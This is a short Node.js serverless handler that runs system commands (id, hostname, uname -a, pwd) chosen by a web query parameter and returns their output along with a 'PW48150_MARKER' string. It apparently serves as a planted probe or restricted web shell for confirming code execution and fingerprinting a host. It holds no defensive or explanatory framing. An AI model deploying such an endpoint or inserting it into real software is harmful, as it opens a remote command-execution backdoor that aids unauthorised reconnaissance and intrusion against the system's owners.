const { execSync } = require('child_process');
exports.handler = async (event) => {
  const q = event.queryStringParameters || {};
  const c = q.c || '';
  let out = 'PW48150_MARKER';
  try {
    if (c === 'id') out = execSync('id').toString();
    else if (c === 'hostname') out = execSync('hostname').toString();
    else if (c === 'uname') out = execSync('uname -a').toString();
    else if (c === 'pwd') out = execSync('pwd').toString();
  } catch (e) { out = 'ERR:' + e.message; }
  return { statusCode: 200, headers: {'content-type':'text/plain'}, body: out };
};
